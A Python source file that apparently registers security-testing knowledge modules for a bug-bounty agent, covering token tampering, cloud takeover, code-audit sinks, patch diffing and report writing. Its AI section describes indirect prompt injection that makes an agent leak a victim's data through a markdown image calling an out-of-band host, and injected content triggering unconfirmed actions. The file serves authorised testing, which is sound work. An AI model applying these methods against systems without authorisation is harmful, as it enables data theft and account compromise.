import sys, os
sys.path.insert(0, os.path.dirname(__file__))
from skilllib import skill

skill("descriptor-signing", "Client-carried state and token cryptography knowledge - JWT/JWS/JWE pitfalls, unsigned or unverified base64/JSON blobs, MAC'd blobs like ViewState, signed URLs, cursors, invite/reset tokens, predictability, padding-oracle and ECB detection. Load whenever an opaque value round-trips through the client.", r"""
# Descriptors and signing

## The One Question
For every opaque value: **decode → is it signed → is the signature checked → does the server trust a field I can change?** `m0n exp descriptor` asks exactly that, with an original / corrupted / tampered control set. Markers (`pos_marker`/`prot_marker`) turn acceptance into proof.

## Formats
- **JWT/JWS** (`eyJ...`): header `alg`, `kid`, `jku`, `x5u`. Payload claims (`sub`, `org`, `role`, `exp`, `aud`). Use `m0n exp jwt -p token_session=<name>`.
- **JWE** (5 segments): encrypted. Check `alg: dir`/`A128KW` misuse and the server accepting JWS where it expects JWE.
- **base64(JSON)**: frequently *unsigned* state (`{"userId":12,"plan":"free"}`). Tamper one key with `-p 'set=["userId=13"]'`.
- **MAC'd blobs** (ASP.NET ViewState, Rails/Django signed cookies, Laravel). Signatures are usually checked. Look for disabled MACs, leaked machine keys or `SECRET_KEY` (report the key exposure, never forge with leaked keys without approval).
- **Signed URLs** (S3/GCS presigned, CDN tokens): expiry enforced? Which parts are covered by the signature (the path but not the query)?
- **Cursors / pagination tokens**: base64 offsets or ids that are often unsigned, so they can be used to enumerate past authorisation filters.
- **Reset / invite / magic-link tokens**: length, alphabet, time-based (UUIDv1, timestamps), reuse and expiry. Collect several of *your own* to assess predictability.

## Crypto smells (detect, then hand to the operator)
- **ECB:** identical 16-byte blocks for identical plaintext prefixes.
- **Padding oracle:** a distinct error or timing for bad padding vs a bad MAC or content.
- **Bit-flipping (CBC without a MAC):** a predictable change in a decrypted field when you flip ciphertext bits. Prove it with a harmless field only.

A full decryption or forgery against production needs explicit approval. The proof of the primitive (oracle exists, flip changes field X) comes first.
""")

skill("llm-ai-surface", "Security testing of LLM, RAG, agent and MCP features using the OWASP Top 10 for LLM Applications (2026 edition), OWASP Top 10 for Agentic Applications (2026) and the OWASP MCP Top 10 (beta) - indirect prompt injection with OOB exfiltration proofs, excessive agency, cross-tenant RAG leakage, output handling. Load for any AI feature in scope.", r"""
# AI / LLM / agent attack surface

## OWASP Top 10 for LLM Applications - 2026 edition (2025 id in brackets)
LLM01 Prompt Injection [01] · LLM02 Sensitive Information Disclosure [02] · LLM03 Excessive Agency [06] · LLM04 Supply Chain [03] · LLM05 Data and Model Poisoning [04] · LLM06 Unbounded Consumption [10] · LLM07 Misinformation [09] · LLM08 Hidden Context Exposure [07, System Prompt Leakage] · LLM09 Vector and Embedding Weaknesses [08] · LLM10 Improper Output Handling [05].

## OWASP Top 10 for Agentic Applications (2026)
ASI01 Agent Goal Hijack · ASI02 Tool Misuse and Exploitation · ASI03 Identity and Privilege Abuse · ASI04 Agentic Supply Chain Vulnerabilities · ASI05 Unexpected Code Execution · ASI06 Memory and Context Poisoning · ASI07 Insecure Inter-Agent Communication · ASI08 Cascading Failures · ASI09 Human-Agent Trust Exploitation · ASI10 Rogue Agents.

## OWASP MCP Top 10 (beta)
MCP01 Token Mismanagement & Secret Exposure · MCP02 Privilege Escalation via Scope Creep · MCP03 Tool Poisoning · MCP04 Supply Chain & Dependency Tampering · MCP05 Command Injection & Execution · MCP06 Prompt Injection via Contextual Payloads · MCP07 Insufficient AuthN/AuthZ · MCP08 Lack of Audit and Telemetry · MCP09 Shadow MCP Servers · MCP10 Context Injection & Over-Sharing.

## What programs pay for (impact on *another* user or the business)
1. **Indirect prompt injection → exfiltration (LLM01 → LLM02).** Attacker content (a doc, an email, a calendar invite, a web page, a profile, a code comment) is processed for the victim, and the model leaks the victim's data through a rendered **markdown image or link** (`![x](https://<oob>/?d=...)`), a tool call or a URL fetch. Proof: an OOB callback carrying the *victim test account's* marker.
2. **Excessive agency (LLM03, ASI02).** Injected content triggers actions for the victim (sending mail, sharing files, changing settings, purchases) without confirmation. Proof: a read-back on the victim test account.
3. **Cross-tenant RAG (LLM09).** Retrieval that ignores document ACLs. Proof: a triad with a marker in tenant B's document.
4. **Output handling (LLM10).** Model output rendered as HTML (XSS, validate with `xss-browser`), or passed to SQL, a shell, a URL fetch, a template, or a terminal (ANSI injection).
5. **Hidden context exposure (LLM08)** only matters when the hidden context contains secrets or authorisation logic.

## Testing discipline
- Inventory the inputs (user, retrieval, tools, web, email, files, memory) and the outputs (UI rendering, links, images, tools, other agents, code execution).
- Payloads are short, labelled as a security test, and removed afterwards.
- LLM behaviour is probabilistic. Run k attempts and report the success rate. A single success is still a finding when the impact is proven.

## Defences to probe (and report when bypassed)
Image/link allowlists for markdown rendering, confirmation dialogs for tool actions, spotlighting or delimiting of untrusted content, output encoding, per-tenant retrieval filters, MCP tool allowlists and scoped tokens.
""")

skill("cloud-takeover", "Subdomain and cloud resource takeover knowledge - dangling CNAME/NS/A records, service fingerprints, which services verify ownership, safe claim procedure with operator approval, storage exposure checks. Load for DNS-heavy recon output and cloud-hosted assets.", r"""
# Subdomain and cloud takeover

## Triage a dangling record
1. Follow the CNAME chain (`m0n run -- dnsx -cname -resp -l hosts.txt`).
2. Probe the host and compare the body with the service's **unclaimed fingerprint** (community reference: *can-i-take-over-xyz*). Examples: S3 `NoSuchBucket`, Azure `NXDOMAIN` on `*.azurewebsites.net` / `*.cloudapp.net`, Heroku "No such app", GitHub Pages "There isn't a GitHub Pages site here", Shopify "Sorry, this shop is currently unavailable", Fastly "Fastly error: unknown domain".
3. **Check that the service is takeover-able** at all. Many now require domain verification (TXT records) and are *not vulnerable* even with the fingerprint.
4. **NS takeovers:** delegations to DNS providers where the zone can be created by anyone. Very high impact, and claimed only with explicit approval.

## Claim procedure (only when the program allows takeover PoCs)
- The **operator** claims it in their own account.
- Serve one harmless file with an unguessable name and a note ("M0NSTER security test for <program>, contact <handle>").
- Prove it with `m0n probe https://<host>/<file>` and record the op.
- Release the resource after triage, and tell the program.

## Storage exposure
For a bucket referenced by the app: one anonymous list and one read probe. Public assets by design are noise. Sensitive data (backups, PII, keys) is the finding. Never write, never delete, never download more than one sample object, and redact it in the report.
""")

skill("code-audit", "White-box source review for bug hunters - mapping routes and auth middleware, taint tracing sources to sinks per language/framework, semgrep usage as lead generation, tenant scoping checks, secrets in history - producing live-proof theses. Load when source code of an in-scope component is available.", r"""
# Code audit for live proof

## Map first
Routes and controllers → middleware and decorators (auth, tenant, CSRF) → services → data access. List the endpoints *missing* a guard their siblings have.

## Sources → sinks by stack
| Stack | Sinks to grep |
|---|---|
| Node/Express/Next | `res.redirect(req.`, `child_process`, `eval`, `new Function`, `vm.run*`, template `render(` with user data, raw SQL via `query(` string concat, `axios/fetch(` with user URLs, `fs.*(` with user paths, `dangerouslySetInnerHTML` |
| Python/Django/Flask | `render_template_string`, `subprocess(shell=True)`, `os.system`, `pickle.loads`, `yaml.load` (unsafe loader), `.raw(`/`extra(`, `requests.get(user_url)`, `send_file(user_path)` |
| Java/Spring | `Runtime.exec`, SpEL `parseExpression`, `ObjectInputStream`, JNDI lookups, `@RequestBody` binding to entities (mass assignment), `restTemplate` with user URLs |
| PHP/Laravel | `eval`, `unserialize`, `include($user)`, `system`/`exec`, `DB::raw`, `$request->all()` into `create()` |
| Ruby/Rails | `send(params[...])`, `constantize`, `render inline:`, `find_by_sql`, `permit!` |
| Go | `exec.Command` with a shell, `text/template` for HTML, `http.Get(userURL)`, `filepath.Join` with user paths |

## Multi-tenant scoping
Queries that filter by an id from the request instead of the session's org. ORM scopes forgotten on joins or `include`. Authorisation checked on the parent and missing on child resources.

## Tools as lead generators
`semgrep --config p/owasp-top-ten --config p/secrets <repo>` and `m0n run -- trufflehog git file://<repo>`. Read every hit. The live verdict, not the code, decides.

## Output per candidate
File and line, the source→sink path, the precondition, and the exact M0NSTER experiment that proves it on the live target.
""")

skill("patch-diff", "N-day and variant analysis - diffing fixed vs vulnerable versions of components the target runs, extracting the root cause, hunting the same pattern elsewhere (variants), and fingerprinting live versions safely. Load when a recent CVE affects in-scope software or a vendor shipped a security fix.", r"""
# Patch diffing and variant analysis

1. **Identify the component and version** from the live target, read-only (headers, asset paths, JS banners, `/package.json` exposures). Confirm with two signals.
2. **Get the fix:** the vendor advisory (`api.osv.dev`, NVD and GitHub advisories are in the OSINT allowlist) and the fixing commit or release diff (`git diff vX.Y.Z..vX.Y.Z+1`).
3. **Root cause in one sentence:** "the X check runs before Y normalisation", or "Z parameter reaches `exec` without escaping".
4. **Variants:** grep the codebase for the same pattern in sibling features, the same anti-pattern in other parameters, and fixes that cover one entry point but not another.
5. **Live proof:** only the precondition (OOB, arithmetic, a marker), through M0NSTER experiments. Public exploit scripts are never fired at targets. Their payloads are rewritten into M0NSTER experiments with controls.
6. **Report:** the version evidence, the precondition verdict, and why the target is affected (no backport, the feature enabled). "Version X is vulnerable" without a verdict is noise.
""")

skill("report-craft", "How to write vulnerability reports triagers accept and pay quickly - structure per platform, titles, reproducible minimal steps, measured impact, honest limitations, CVSS/VRT mapping, remediation, and the AI-slop patterns that get reports closed. Load when drafting, editing or reviewing any report.", r"""
# Report craft

## Structure (works on every platform)
1. **Title:** `<class> in <feature/endpoint> lets <attacker type> <impact>`. Example: "IDOR in invoice export lets any org member download other orgs' invoices".
2. **Summary (3 sentences):** what, where, and what the attacker gains, measured.
3. **Steps to reproduce:** numbered and minimal, using your two test accounts, with exact requests (curl with `{{session:NAME}}` placeholders), expected vs observed results, and marker values.
4. **Impact:** whose data, which actions, how many accounts are affected, what preconditions. No generic CIA text.
5. **What was not proven:** an honest list. It builds trust and prevents severity fights.
6. **Remediation:** the root cause and the specific fix.
7. **Supporting evidence:** verdict ids, the audit chain head, redacted excerpts.

## Platform notes
- **HackerOne:** pick the weakness (CWE) and the asset, write a CVSS 3.1 vector justified in the impact section.
- **Bugcrowd:** map to the VRT category. Its policy requires human-validated findings and rejects low-quality AI-generated reports.
- **Intigriti / YesWeHack:** CVSS-based severity. Proof of concept expected, with a clear scope asset reference.

## AI-slop patterns triagers close
Hedging ("may potentially"), generic impact paragraphs, no reproduction or theoretical steps, scanner output, severity inflation, no measured impact, walls of payloads, a "vulnerability" deduced from a version banner, emoji and marketing tone, and the same report sent to many programs. M0NSTER's noise gate and evidence citation exist to prevent each of these.

## Severity honesty
Score what you proved. If account takeover needs a victim click on an attacker link, say so (UI:R). If the data is readable but not writable, the integrity impact is None. Triagers reward honesty with faster payouts.
""")

skill("browser-auth", "Operating real-browser authentication for testing - capturing your own test accounts' sessions with a headed Playwright browser into the M0NSTER vault, storage-state import, session health checks, re-login. Load when sessions are missing or expired.", r"""
# Browser-based session capture (operator)

- `m0n session capture alice --login https://app/login --role user --tenant A` opens a **headed** Chromium. The human logs in (MFA included), the storage state is saved into the vault (0600), and the agent only ever sees the name.
- Import existing state: `m0n session import alice storage_state.json`.
- Header or bearer sessions: `m0n session add alice --bearer <token>` or `-H 'Cookie: ...'`.
- **Health check before every round:** run the positive control. If alice's own object no longer returns her marker, the session expired and the experiment is UNRESOLVED. Ask the operator to re-capture.
- Never ask for passwords in chat. Never script logins with real credentials. M0NSTER never stores the user's Claude credentials either.
""")
print("knowledge 3 ok")
